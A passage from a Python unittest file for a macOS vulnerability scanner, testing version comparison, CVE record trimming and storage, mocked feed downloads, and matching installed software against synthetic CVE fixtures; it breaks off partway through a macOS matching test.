"""Tests that run anywhere: no network, no system changes, no real CVE database.

    python3 -m unittest discover -s tests
"""
import gzip
import hashlib
import http.client
import io
import json
import os
import platform
import plistlib
import re
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from unittest import mock
from contextlib import redirect_stderr, redirect_stdout
from datetime import date, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from mvs import (actions, ai, cve_fetcher, fix_matrix, hardening, inventory, macutil, malware_scan, matcher,  # noqa: E402
                 netutil, packages, plural, report, virus_scan)
import macvulnscan  # noqa: E402
try:
    from mvs import gui, gui_ai
except ImportError:  # Python built without tkinter
    gui = gui_ai = None
from mvs.cve_fetcher import CveStore, FeedSync, MemoryStore, every_product_key, trim_cve  # noqa: E402
from mvs.inventory import (DEMO_INVENTORY, describe_os, load_snapshot, parse_brew, parse_install_history,  # noqa: E402
                           pick_receipts, save_snapshot)
from mvs.matcher import Matcher, affected_status, parse_range  # noqa: E402
from mvs.versioncmp import compare_versions, parse_cpe, version_in_range  # noqa: E402

SEQUOIA = describe_os('15.6.1', '24G90', '', 'arm64')


def app(name, version, publisher='', source='app', **extra):
    return dict({'name': name, 'version': version, 'publisher': publisher, 'source': source}, **extra)


def inv(*software, os_info=None, updates=()):
    return {'os': os_info or {}, 'software': list(software), 'updates': list(updates)}


def cfg_cve(cid, *criteria, published='2026-06-01', node_op='OR', conf_op='OR', nodes=None):
    """A trimmed record with NVD configurations. criteria: (cpe, bounds dict)."""
    if nodes is None:
        nodes = [{'op': node_op, 'neg': False,
                  'match': [dict({'cpe': cpe, 'vuln': True}, **bounds) for cpe, bounds in criteria]}]
    return {'id': cid, 'published': published, 'modified': published, 'desc': 'test',
            'cvss': {'score': 7.5, 'severity': 'High'}, 'refs': [],
            'configs': [{'op': conf_op, 'neg': False, 'nodes': nodes}]}


def aff_cve(cid, vendor, product, versions, published='2026-06-01', default='', platforms=None):
    entry = {'vendor': vendor, 'product': product, 'versions': versions}
    if default:
        entry['default'] = default
    if platforms:
        entry['platforms'] = platforms
    return {'id': cid, 'published': published, 'modified': published, 'desc': 'test',
            'cvss': {'score': 9.8, 'severity': 'Critical'}, 'refs': [], 'affected': [entry]}


def ids(result):
    return sorted(f['cve_id'] for f in result['findings'])


def match(cves, inventory):
    return Matcher(MemoryStore(cves)).run(inventory)


class Helpers(unittest.TestCase):
    def test_plural(self):
        self.assertEqual(plural(1, 'product'), '1 product')
        self.assertEqual(plural(0, 'product'), '0 products')
        self.assertEqual(plural(2, 'match', 'matches'), '2 matches')


class Network(unittest.TestCase):
    def test_answers_have_a_size_limit(self):
        class Answer:
            def __init__(self, body, headers):
                self.body, self.headers = body, headers

            def read(self, n):
                return self.body[:n]
        bomb = gzip.compress(b'0' * (netutil.MAX_BODY + 10))
        with self.assertRaises(OSError):
            netutil._body(Answer(bomb, {'Content-Encoding': 'gzip'}), 'https://api.osv.dev/x')
        with self.assertRaises(OSError):
            netutil._body(Answer(b'x' * 10, {'Content-Encoding': 'gzip'}), 'https://api.osv.dev/x')
        self.assertEqual(netutil._body(Answer(gzip.compress(b'{}'), {'Content-Encoding': 'gzip'}), 'https://h/'), b'{}')
        with self.assertRaises(OSError):  # a gzip stream cut short
            netutil._body(Answer(gzip.compress(b'{"a": 1}' * 100)[:-12], {'Content-Encoding': 'gzip'}), 'https://h/')

    def test_dropped_connection_is_an_oserror(self):
        srv = socket.socket()
        srv.bind(('127.0.0.1', 0))
        srv.listen(1)
        self.addCleanup(srv.close)

        def serve():
            conn, _ = srv.accept()
            conn.recv(4096)
            conn.sendall(b'HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\nshort!')
            conn.close()
        threading.Thread(target=serve, daemon=True).start()
        with self.assertRaises(OSError):
            netutil.http_get_bytes('http://127.0.0.1:%d/' % srv.getsockname()[1], timeout=5)


class Versions(unittest.TestCase):
    def test_compare(self):
        self.assertEqual(compare_versions('1.0', '1.0.0'), 0)
        self.assertLess(compare_versions('3.0.0rc1', '3.0.0'), 0)
        self.assertGreater(compare_versions('1.1.1w', '1.1.1'), 0)
        self.assertLess(compare_versions('9.9', '10.0'), 0)
        self.assertLess(compare_versions('10.0.26200.9000', '10.0.26200.9711'), 0)
        self.assertEqual(compare_versions('2.0.0-beta', '2.0-beta'), 0)
        self.assertEqual(compare_versions('1.1a', '1.1.0a'), 0)
        self.assertTrue(version_in_range('2.0.0-beta', end_incl='2.0-beta'))
        self.assertGreater(compare_versions('1' * 5000, '9' * 4999), 0)  # no int() limit

    def test_range(self):
        self.assertTrue(version_in_range('2.5', start_incl='2.0', end_excl='3.0'))
        self.assertFalse(version_in_range('3.0', start_incl='2.0', end_excl='3.0'))
        self.assertTrue(version_in_range('3.0', end_incl='3.0'))
        self.assertFalse(version_in_range('2.0', start_excl='2.0'))

    def test_cpe(self):
        cpe = parse_cpe(r'cpe:2.3:a:notepad-plus-plus:notepad\+\+:8.4:*:*:*:*:*:*:*')
        self.assertEqual((cpe['vendor'], cpe['product'], cpe['version']),
                         ('notepad-plus-plus', 'notepad++', '8.4'))
        self.assertIsNone(parse_cpe('not a cpe'))


RAW = {'cve': {
    'id': 'CVE-2099-0001', 'published': '2099-01-02T10:00:00.000', 'lastModified': '2099-01-03T00:00:00.000',
    'vulnStatus': 'Analyzed',
    'descriptions': [{'lang': 'es', 'value': 'hola'}, {'lang': 'en', 'value': 'A  flaw.'}],
    'metrics': {'cvssMetricV31': [
        {'type': 'Secondary', 'cvssData': {'baseScore': 5.0, 'baseSeverity': 'MEDIUM', 'vectorString': 'x'}},
        {'type': 'Primary', 'cvssData': {'baseScore': 8.8, 'baseSeverity': 'HIGH', 'vectorString': 'y'}}]},
    'references': [{'url': 'https://example.com/a'},
                   {'url': 'https://example.com/advisory', 'tags': ['Vendor Advisory']}],
    'cisaExploitAdd': '2099-01-05', 'cisaActionDue': '2099-01-26',
    'configurations': [{'nodes': [{'operator': 'OR', 'negate': False, 'cpeMatch': [
        {'vulnerable': True, 'criteria': 'cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*',
         'versionEndExcluding': '23.01'}]}]}],
    'affected': [{'affectedData': [{'vendor': '7-Zip', 'product': '7-Zip',
                                    'versions': [{'version': '0', 'lessThan': '23.01', 'status': 'affected'}]}]}],
}}


class Trim(unittest.TestCase):
    def test_record(self):
        t = trim_cve(RAW)
        self.assertEqual(t['published'], '2099-01-02')
        self.assertEqual(t['desc'], 'A flaw.')
        self.assertEqual((t['cvss']['score'], t['cvss']['severity']), (8.8, 'High'))
        self.assertEqual(t['refs'][0][0], 'https://example.com/advisory')
        self.assertEqual(t['kev']['due'], '2099-01-26')
        self.assertEqual(t['configs'][0]['nodes'][0]['match'][0]['ee'], '23.01')
        self.assertNotIn('affected', t)  # NVD configurations win over vendor ranges
        self.assertEqual(cve_fetcher.keys_of(t), {'7zip:7zip'})

    def test_vendor_ranges_kept_without_configs(self):
        raw = json.loads(json.dumps(RAW))
        del raw['cve']['configurations']
        t = trim_cve(raw)
        self.assertEqual(t['affected'][0]['versions'], [{'v': '0', 'status': 'affected', 'lt': '23.01'}])

    def test_dropped(self):
        raw = json.loads(json.dumps(RAW))
        raw['cve']['vulnStatus'] = 'Rejected'
        self.assertTrue(trim_cve(raw)['drop'])
        raw = json.loads(json.dumps(RAW))
        raw['cve']['configurations'][0]['nodes'][0]['cpeMatch'][0]['criteria'] = \
            'cpe:2.3:o:linux:linux_kernel:*:*:*:*:*:*:*:*'
        self.assertTrue(trim_cve(raw)['drop'])  # Linux only: nothing that runs on a Mac
        self.assertIsNone(trim_cve({'cve': {}}))


class Store(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.store = CveStore(os.path.join(self.dir.name, 'db.sqlite'))

    def tearDown(self):
        self.store.close()
        self.dir.cleanup()

    def _feed(self, records):
        text = json.dumps({'resultsPerPage': len(records), 'vulnerabilities': records}).encode('utf-8')
        path = os.path.join(self.dir.name, 'feed.json.gz')
        with gzip.open(path, 'wb') as f:
            f.write(text)
        return path, hashlib.sha256(text).hexdigest()

    def test_put_and_lookup(self):
        t = trim_cve(RAW)
        self.assertTrue(self.store.is_empty())
        self.assertEqual(self.store.put(t), 'new')
        self.assertFalse(self.store.is_empty())
        self.assertEqual(self.store.put(t), 'same')
        self.assertEqual(self.store.put(dict(t, modified='2099-02-01')), 'changed')
        self.assertEqual([c['id'] for c in self.store.candidates(['7zip:7zip'])], ['CVE-2099-0001'])
        self.assertEqual(self.store.put({'id': t['id'], 'modified': 'x', 'drop': True}), 'removed')
        self.assertEqual(self.store.candidates(['7zip:7zip']), [])
        self.assertEqual(self.store.count(), 0)

    def test_every_product_key_finds_the_vendor_only(self):
        for cid, vendor in (('CVE-1', 'Go standard library'), ('CVE-2', 'Go standard libraryx')):
            self.store.put(aff_cve(cid, vendor, 'net/http', [{'v': '0', 'status': 'affected', 'lt': '1.2'}]))
        key = every_product_key('Go standard library')
        for store in (self.store, MemoryStore([aff_cve('CVE-1', 'Go standard library', 'net/http', []),
                                               aff_cve('CVE-2', 'Go standard libraryx', 'net/http', [])])):
            self.assertEqual([c['id'] for c in store.candidates([key])], ['CVE-1'])

    def test_import_checks_the_checksum(self):
        path, sha = self._feed([RAW])
        sync = FeedSync(self.store, self.dir.name)
        with self.assertRaises(RuntimeError):
            sync.import_file(path, '0' * 64)
        self.assertEqual(self.store.count(), 0)  # rolled back
        counts = sync.import_file(path, sha)
        self.store.commit()
        self.assertEqual((counts['records'], counts['new'], self.store.count()), (1, 1, 1))

    def test_sync_downloads_each_feed_once(self):
        path, sha = self._feed([RAW])
        with open(path, 'rb') as f:
            body = f.read()
        fetched, lines = [], []

        def fake_meta(url, timeout=60):
            return 'lastModifiedDate:2099-01-01\nsize:1\ngzSize:%d\nsha256:%s\n' % (len(body), sha.upper())

        def fake_download(url, dest, timeout=120, progress=None):
            fetched.append(url.rsplit('-', 1)[-1])
            with open(dest, 'wb') as f:
                f.write(body)
            if progress:  # pretend it is a large feed, to see the progress lines
                for done in range(0, 41, 10):
                    progress(done * 1048576, 40 * 1048576)
            return dest

        old = cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download
        cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download = fake_meta, fake_download
        try:
            year = date.today().year
            summary = FeedSync(self.store, self.dir.name, log=lines.append).sync(since_year=year)
            self.assertEqual(fetched, ['%d.json.gz' % year, 'modified.json.gz'])
            self.assertEqual(summary['new'], 1)
            self.assertIn('  feed %d: 100%%' % year, lines)
            again = FeedSync(self.store, self.dir.name).sync(since_year=year)
            self.assertIn('skipped', again)  # inside the six-hour window nothing is fetched
            self.assertEqual(len(fetched), 2)
        finally:
            cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download = old

    def test_new_year_feed_not_published_yet(self):
        path, sha = self._feed([RAW])
        with open(path, 'rb') as f:
            body = f.read()
        year = date.today().year
        fetched = []

        def fake_meta(url, timeout=60):
            if str(year) in url:
                raise cve_fetcher.netutil.HttpError(404)
            return 'gzSize:%d\nsha256:%s\n' % (len(body), sha.upper())

        def fake_download(url, dest, timeout=120, progress=None):
            fetched.append(url.rsplit('-', 1)[-1])
            with open(dest, 'wb') as f:
                f.write(body)
            return dest

        old = cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download
        cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download = fake_meta, fake_download
        try:
            FeedSync(self.store, self.dir.name).sync(since_year=year)
            self.assertEqual(fetched, ['modified.json.gz'])
        finally:
            cve_fetcher.netutil.http_get_text, cve_fetcher.netutil.http_download = old


class VendorRanges(unittest.TestCase):
    def status(self, version, versions, default=''):
        entry = {'vendor': 'v', 'product': 'p', 'versions': versions}
        if default:
            entry['default'] = default
        return affected_status(version, entry)

    def test_dialects_seen_in_real_records(self):
        A = 'affected'
        def st(version, **v):
            return self.status(version, [dict(v, status=v.get('status', A))], v.pop('default', ''))[0]
        self.assertEqual(st('10.20.0', v='10.0.0', lt='V10.24.24'), A)          # upper-case V
        self.assertEqual(st('23.0', v='23.1 and earlier versions'), A)
        self.assertEqual(st('2312', v='Horizon Client for macOS 2406 or earlier'), A)
        self.assertEqual(st('2407', v='Horizon Client for macOS 2406 or earlier'), 'unknown')
        self.assertEqual(st('2024.1', v='before version 2024.2'), A)
        self.assertEqual(st('2.0.0', v='1.1.4 to 2.0.3'), A)
        self.assertEqual(st('2.6.3', v='2.6.x'), A)
        self.assertEqual(st('2.7.0', v='2.6.x'), 'unknown')
        self.assertEqual(st('1.1.0', v='0', le='<= 1.1.4'), A)                 # comparator inside le

    def test_one_fix_per_line(self):
        v = [{'v': '<4.4.18, <5.2.9, <6.0.7', 'status': 'affected'}]
        self.assertEqual(self.status('5.2.8', v, 'unaffected')[1]['fixed'], '5.2.9')
        for fixed in ('4.4.18', '5.2.9', '5.2.10', '6.0.7'):
            self.assertEqual(self.status(fixed, v, 'unaffected')[0], 'unaffected', fixed)
        self.assertEqual(self.status('3.9', v, 'unaffected')[0], 'affected')

    def test_named_version_beats_a_wider_range(self):
        kea = [{'v': '3.0.1', 'le': '3.0.1', 'status': 'affected'},
               {'v': '3.0.0', 'le': '3.0.0', 'status': 'unaffected'}]
        self.assertEqual(self.status('3.0.0', kea)[0], 'unaffected')
        self.assertEqual(self.status('3.0.1', kea)[0], 'affected')
        hirschmann = [{'v': '0', 'le': '07.0.02', 'status': 'affected'}, {'v': '06.0.07', 'status': 'unaffected'}]
        self.assertEqual(self.status('06.0.07', hirschmann)[0], 'unaffected')
        self.assertEqual(self.status('06.0.06', hirschmann)[0], 'affected')
        bind = [{'v': '9.11.3-S1', 'le': '9.16.50-S1', 'status': 'affected'},
                {'v': '9.0.0', 'le': '9.20.10', 'status': 'unaffected'}]
        self.assertEqual(self.status('9.16.50-S1', bind)[0], 'affected')   # the narrower range decides
        self.assertEqual(self.status('9.18.0', bind)[0], 'unaffected')
        fp = [{'v': '<12.0.2 FP6, <14.0 FP4', 'status': 'affected'}]
        self.assertEqual(self.status('12.0.2', fp, 'unaffected')[0], 'affected')
        chrome = [{'v': '130.0.1', 'lt': '130.0.1', 'status': 'affected'}]  # v == lt means "before"
        self.assertEqual(self.status('130.0.1', chrome)[0], 'unknown')

    def test_plain_bounds(self):
        v = [{'v': '2.0', 'status': 'affected', 'lt': '2.4.1'}]
        self.assertEqual(self.status('2.3', v)[0], 'affected')
        self.assertEqual(self.status('2.3', v)[1]['fixed'], '2.4.1')
        self.assertEqual(self.status('2.4.1', v)[0], 'unknown')
        self.assertEqual(self.status('1.9', v)[0], 'unknown')
        self.assertEqual(self.status('1.5', [{'v': '0', 'status': 'affected', 'le': '1.5'}])[0], 'affected')

    def test_free_text(self):
        self.assertEqual(self.status('2.2', [{'v': '>= 2.0.0, < 2.4.1', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('2.53.0', [{'v': '< 2.53.0.windows.3', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('3.1', [{'v': 'before 3.2', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('3.1', [{'v': '3.1', 'status': 'affected'}])[0], 'affected')
        self.assertIsNone(parse_range({'v': 'see advisory'}))
        self.assertIsNone(parse_range({'v': '16.0.1', 'lt': 'https://aka.ms/OfficeSecurityReleases'}))

    def test_chrome_repeats_the_fixed_version(self):
        v = [{'v': '149.0.7827.53', 'status': 'affected', 'lt': '149.0.7827.53'}]
        self.assertEqual(self.status('148.0.1.1', v)[0], 'affected')
        self.assertEqual(self.status('149.0.7827.53', v)[0], 'unknown')

    def test_node_gives_last_affected_per_line(self):
        v = [{'v': '22.19.0', 'status': 'affected', 'le': '22.19.0'},
             {'v': '24.9.0', 'status': 'affected', 'le': '24.9.0'}]
        status, detail = self.status('24.2.0', v, 'unaffected')
        self.assertEqual(status, 'affected')
        self.assertTrue(detail['inferred'])
        self.assertEqual(self.status('24.10.0', v, 'unaffected')[0], 'unaffected')
        self.assertEqual(self.status('23.1.0', v, 'unaffected')[0], 'unaffected')

    def test_mozilla_lists_only_fixed_lines(self):
        v = [{'v': '153.0.3', 'status': 'unaffected', 'le': '*'},
             {'v': '140.9', 'status': 'unaffected', 'le': '140.*'}]
        status, detail = self.status('150.0', v)
        self.assertEqual((status, detail['fixed']), ('affected', '153.0.3'))
        self.assertEqual(self.status('140.2', v)[1]['fixed'], '140.9')
        self.assertEqual(self.status('153.0.3', v)[0], 'unaffected')
        self.assertEqual(self.status('140.9.1', v)[0], 'unaffected')

    def test_default_affected(self):
        v = [{'v': '5.0', 'status': 'unaffected', 'le': '*'}]
        self.assertEqual(self.status('4.0', v, 'affected')[0], 'affected')
        self.assertEqual(self.status('5.1', v, 'affected')[0], 'unaffected')


class ProductMap(unittest.TestCase):
    def test_versions_and_keys(self):
        m = Matcher(MemoryStore([]))
        t, _row = m._app_target(app('Python 3.13.14 (python.org)', '3.13.14', source='pkg'))
        self.assertEqual(t['version'], '3.13.14')
        self.assertIn('python:python', t['keys'])
        t, _row = m._app_target(app('Python 3.13 (python.org)', '3.13.14', source='pkg'))  # the name the inventory now gives
        self.assertIn('python:python', t['keys'])
        t, _row = m._app_target(app('Docker', '4.87.0'))
        self.assertEqual(t['keys'], {'docker:desktop', 'docker:dockerdesktop'})
        t, _row = m._app_target(app('git', '2.50.1', 'Homebrew', source='brew', brew='git'))
        self.assertIn('gitscm:git', t['keys'])

    def test_kind_must_fit(self):
        m = Matcher(MemoryStore([]))
        # A Homebrew formula entry does not catch an app of the same name, and the reverse.
        self.assertIsNone(matcher.find_entry(app('Git', '2.50', source='app')))
        self.assertIsNotNone(matcher.find_entry(app('git', '2.50', source='brew')))
        self.assertIsNone(matcher.find_entry(app('google chrome', '150', source='brew')))
        self.assertEqual(matcher.find_entry(app('Wireshark', '4.4', source='pkg'))['src'], 'app')
        self.assertEqual(m._app_target(app('Steam', '1.0', 'Valve'))[1]['status'], 'not-comparable')

    def test_guess_keys(self):
        keys = matcher.guess_keys(app('Contoso Label Printer', '2.1.0', 'Contoso Ltd'))
        self.assertIn('contoso:labelprinter', keys)
        self.assertEqual(matcher.clean_name('Foo Bar version 1.2.3 (64-bit)'), 'Foo Bar')
        self.assertEqual(matcher.guess_keys(app('Root', '1.0', 'Root Inc')), set())  # too short to trust


class Matching(unittest.TestCase):
    def test_application_range(self):
        cves = [cfg_cve('CVE-1', ('cpe:2.3:a:videolan:vlc_media_player:*:*:*:*:*:*:*:*', {'ee': '3.0.21'})),
                cfg_cve('CVE-2', ('cpe:2.3:a:videolan:vlc_media_player:*:*:*:*:*:*:*:*', {'ee': '3.0.10'})),
                cfg_cve('CVE-3', ('cpe:2.3:a:videolan:vlc_media_player:3.0.16:*:*:*:*:*:*:*', {}))]
        r = match(cves, inv(app('VLC', '3.0.16', 'VideoLAN', cask='vlc')))
        self.assertEqual(ids(r), ['CVE-1', 'CVE-3'])
        f = [x for x in r['findings'] if x['cve_id'] == 'CVE-1'][0]
        self.assertEqual((f['fixed_in'], f['fix_exact'], f['confidence']), ('3.0.21', True, 'confirmed'))
        self.assertEqual(f['cask'], 'vlc')

    def test_other_platforms_do_not_match(self):
        def on(os_cpe, cid):
            return cfg_cve(cid, nodes=[
                {'op': 'OR', 'neg': False, 'match': [
                    {'cpe': 'cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', 'vuln': True, 'ee': '200.0'}]},
                {'op': 'OR', 'neg': False, 'match': [{'cpe': os_cpe, 'vuln': False}]}], conf_op='AND')
        cves = [cfg_cve('CVE-A', ('cpe:2.3:a:google:chrome:*:*:*:*:*:android:*:*', {'ee': '200.0'})),
                on('cpe:2.3:o:linux:linux_kernel:-:*:*:*:*:*:*:*', 'CVE-L'),
                on('cpe:2.3:o:microsoft:windows:-:*:*:*:*:*:*:*', 'CVE-W'),
                on('cpe:2.3:o:apple:macos:-:*:*:*:*:*:*:*', 'CVE-M'),
                cfg_cve('CVE-ANY', ('cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', {'ee': '200.0'}))]
        r = match(cves, inv(app('Google Chrome', '150.0.1.1', 'Google LLC'), os_info=SEQUOIA))
        self.assertEqual(ids(r), ['CVE-ANY', 'CVE-M'])

    def test_vendor_platforms(self):
        cves = [aff_cve('CVE-WIN', 'Zoom', 'Zoom Workplace', [{'v': '0', 'status': 'affected', 'lt': '6.5.0'}],
                        platforms=['Windows']),
                aff_cve('CVE-MAC', 'Zoom', 'Zoom Workplace', [{'v': '0', 'status': 'affected', 'lt': '6.5.0'}],
                        platforms=['macOS'])]
        cves[0]['affected'][0]['product'] = cves[1]['affected'][0]['product'] = 'Zoom'
        r = match(cves, inv(app('zoom.us', '6.1.0 (12345)', 'Zoom Video Communications, Inc.')))
        self.assertEqual(ids(r), ['CVE-MAC'])

    def test_old_record_without_versions_is_left_out(self):
        cves = [cfg_cve('CVE-OLD', ('cpe:2.3:a:microsoft:edge:*:*:*:*:*:*:*:*', {}), published='2017-05-12'),
                cfg_cve('CVE-NEW', ('cpe:2.3:a:microsoft:edge:*:*:*:*:*:*:*:*', {}), published='2999-01-01')]
        r = match(cves, inv(app('Microsoft Edge', '158.0.1.1')))
        self.assertEqual(ids(r), ['CVE-NEW'])
        self.assertEqual(r['findings'][0]['confidence'], 'likely')
        self.assertEqual(r['unversioned'], 1)

    def test_name_match_is_labelled(self):
        cves = [cfg_cve('CVE-C', ('cpe:2.3:a:contoso:label_printer_utility:*:*:*:*:*:*:*:*', {'ee': '3.0'}))]
        r = match(cves, inv(app('Contoso Label Printer Utility', '2.1.0', 'Contoso Ltd')))
        self.assertEqual(ids(r), ['CVE-C'])
        self.assertEqual(r['findings'][0]['confidence'], 'name')
        self.assertEqual(r['coverage'][0]['status'], 'name-matched')

    def test_update_fields_name_one_build(self):
        cves = [cfg_cve('CVE-U', ('cpe:2.3:a:videolan:vlc_media_player:*:rc2:*:*:*:*:*:*', {}))]
        self.assertEqual(ids(match(cves, inv(app('VLC', '3.0.16', 'VideoLAN')))), [])
        mac = dict(SEQUOIA)
        cves = [cfg_cve('CVE-M', ('cpe:2.3:o:apple:macos:%s:security_update_2025-002:*:*:*:*:*:*' % mac['version'], {}))]
        self.assertEqual(ids(match(cves, inv(os_info=mac))), [])

    def test_records_for_another_os_are_left_out(self):
        cves = [cfg_cve('CVE-W', ('cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', {'ee': '200.0'})),
                cfg_cve('CVE-M', ('cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', {'ee': '200.0'})),
                cfg_cve('CVE-A', ('cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', {'ee': '200.0'}))]
        cves[0]['desc'] = 'Use after free in ANGLE in Google Chrome on Windows prior to 200.0 allowed x. More.'
        cves[1]['desc'] = 'Use after free in Google Chrome on Windows and macOS prior to 200.0 allowed x.'
        cves[2]['desc'] = 'Use after free in Google Chrome on Windows prior to 200.0 allowed a remote attacker to'  # cut off
        r = match(cves, inv(app('Google Chrome', '150.0.1.1', 'Google LLC')))
        self.assertEqual(ids(r), ['CVE-A', 'CVE-M'])
        self.assertEqual(r['other_os'], 1)
        self.assertTrue(matcher.other_os_only('Spoofing issue in the Downloads component in Firefox for Android. '
                                              'This vulnerability was fixed in Firefox 159.'))

    def test_go_package_records_match_the_toolchain(self):
        cves = [aff_cve('CVE-HTTP', 'Go standard library', 'net/http',
                        [{'v': '0', 'status': 'affected', 'lt': '1.26.5'}]),
                aff_cve('CVE-CMD', 'Go toolchain', 'cmd/go', [{'v': '0', 'status': 'affected', 'lt': '1.26.5'}]),
                aff_cve('CVE-OLD', 'Go standard library', 'net/http',
                        [{'v': '0', 'status': 'affected', 'lt': '1.20.1'}]),
                aff_cve('CVE-X', 'golang', 'crypto', [{'v': '0', 'status': 'affected', 'lt': '9.0'}])]
        go = {'name': 'go', 'version': '1.26.1', 'publisher': 'Homebrew', 'source': 'brew', 'brew': 'go', 'path': ''}
        self.assertEqual(ids(match(cves, inv(go))), ['CVE-CMD', 'CVE-HTTP'])

    def test_default_affected_stops_at_a_named_fix(self):
        def status(version, versions):
            return affected_status(version, {'versions': versions, 'default': 'affected'})[0]
        before = [{'v': '0', 'status': 'affected', 'lt': '8.30.1'}]
        self.assertEqual(status('8.30.0', before), 'affected')
        self.assertEqual(status('8.30.1', before), 'unknown')  # "prior to 8.30.1"
        # "Through 8.30.1" and a single listed version name no fix: newer stays a guess.
        self.assertEqual(status('8.30.2', [{'v': '0', 'status': 'affected', 'le': '8.30.1'}]), 'affected')
        self.assertEqual(status('2.0', [{'v': '1.5', 'status': 'affected'}]), 'affected')
        mapped = {'name': 'gitleaks', 'version': '8.30.1', 'publisher': 'Homebrew', 'source': 'brew',
                  'brew': 'gitleaks', 'path': ''}
        cves = [aff_cve('CVE-LT', 'gitleaks', 'gitleaks', before, default='affected'),
                aff_cve('CVE-LE', 'gitleaks', 'gitleaks', [{'v': '0', 'status': 'affected', 'le': '8.30.1'}])]
        self.assertEqual(ids(match(cves, inv(mapped))), ['CVE-LE'])

    def test_name_match_skips_records_about_another_kind_of_product(self):
        cves = [aff_cve('CVE-EXT', 'authenticator', 'authenticator', [{'v': '0', 'status': 'affected', 'lt': '8.0.0'}]),
                aff_cve('CVE-APP', 'authenticator', 'authenticator', [{'v': '0', 'status': 'affected', 'lt': '8.0.0'}]),
                aff_cve('CVE-BOTH', 'authenticator', 'authenticator', [{'v': '0', 'status': 'affected', 'lt': '8.0.0'}])]
        cves[0]['desc'] = 'Authenticator is a browser extension that generates codes. More text.'
        cves[1]['desc'] = 'Authenticator before 8.0.0 stores codes in plain text.'
        cves[2]['desc'] = 'The Authenticator desktop app and browser extension before 8.0.0 leak codes.'
        r = match(cves, inv(app('Authenticator', '1.4.5')))
        self.assertEqual(sorted(f['cve_id'] for f in r['findings']), ['CVE-APP', 'CVE-BOTH'])

    def test_firefox_esr_is_kept_apart(self):
        cves = [cfg_cve('CVE-R', ('cpe:2.3:a:mozilla:firefox:*:*:*:*:-:*:*:*', {'ee': '150.0'})),
                cfg_cve('CVE-E', ('cpe:2.3:a:mozilla:firefox:*:*:*:*:esr:*:*:*', {'ee': '140.9'}))]
        self.assertEqual(ids(match(cves, inv(app('Firefox', '140.0')))), ['CVE-R'])
        self.assertEqual(ids(match(cves, inv(app('Firefox ESR', '140.2')))), ['CVE-E'])

    def test_esr_ignores_plain_firefox_vendor_ranges(self):
        cves = [aff_cve('CVE-PLAIN', 'Mozilla', 'Firefox', [{'v': '0', 'status': 'affected', 'lt': '150.0'}]),
                aff_cve('CVE-ESR', 'Mozilla', 'Firefox ESR', [{'v': '0', 'status': 'affected', 'lt': '140.9'}])]
        self.assertEqual(ids(match(cves, inv(app('Firefox ESR', '140.2')))), ['CVE-ESR'])

    def test_vendor_record_without_versions_ages_out(self):
        cves = [aff_cve('CVE-OLD', 'Microsoft', 'Edge', [], published='2017-05-12', default='affected'),
                aff_cve('CVE-NEW', 'Microsoft', 'Edge', [], published='2999-01-01', default='affected')]
        r = match(cves, inv(app('Microsoft Edge', '158.0.1.1')))
        self.assertEqual(ids(r), ['CVE-NEW'])
        # Fixed lines are version data: an old record with them still counts.
        fixed = [{'v': '130.0', 'lt': '131.0', 'status': 'unaffected'},
                 {'v': '140.0', 'lt': '*', 'status': 'unaffected'}]
        cves = [aff_cve('CVE-OLD', 'Microsoft', 'Edge', fixed, published='2023-05-12', default='affected')]
        self.assertEqual(ids(match(cves, inv(app('Microsoft Edge', '120.0.1.1')))), ['CVE-OLD'])

    def test_default_affected_is_a_guess(self):
        points = [{'v': '1.21.0', 'status': 'affected'}, {'v': '1.22', 'status': 'affected'}]
        cve = aff_cve('CVE-G', 'golang', 'go', points, default='affected')
        r = match([cve], inv(app('go', '1.27.4', source='brew', brew='go')))
        self.assertEqual([f['confidence'] for f in r['findings']], ['likely'])
        # The project's own entry in the same record clears this version.
        cve['affected'].append({'vendor': 'golang', 'product': 'go', 'default': 'unaffected',
                                'versions': [{'v': '0', 'status': 'affected', 'lt': '1.22.3'}]})
        self.assertEqual(ids(match([cve], inv(app('go', '1.27.4', source='brew', brew='go')))), [])
        self.assertEqual(ids(match([cve], inv(app('go', '1.22.0', source='brew', brew='go')))), ['CVE-G'])
        # A real range hit is kept whatever order the entries come in.
        guess = {'vendor': 'golang', 'product': 'go', 'default': 'affected', 'versions': [{'v': '1.0', 'status': 'affected'}]}
        real = {'vendor': 'golang', 'product': 'go', 'versions': [{'v': '0', 'status': 'affected', 'le': '1.6'}]}
        other = {'vendor': 'golang', 'product': 'go', 'default': 'unaffected',
                 'versions': [{'v': '2.0', 'status': 'affected', 'lt': '2.3'}]}
        for order in ([guess, real, other], [real, guess, other]):
            cve['affected'] = order
            self.assertEqual(ids(match([cve], inv(app('go', '1.5', source='brew', brew='go')))), ['CVE-G'])

    def test_numbers_in_a_hand_written_inventory(self):
        r = match([], {'software': [{'name': 'VLC', 'version': 3.0, 'source': 'app'}, 'junk'],
                       'os': {'version': 15.6}})
        self.assertEqual(r['coverage'][1]['version'], '3.0')


class MacosMatching(unittest.TestCase):
    CVES = [
        cfg_cve('CVE-B', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'si': '15.0', 'ee': '15.7'})),
        cfg_cve('CVE-F', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'si': '15.0', 'ee': '15.5'})),
        cfg_cve('CVE-14', ('cpe:2.3:o:apple:macos:*:*:*:*:*:*:*:*', {'si': '14.0', 'ee': '14.8'})),
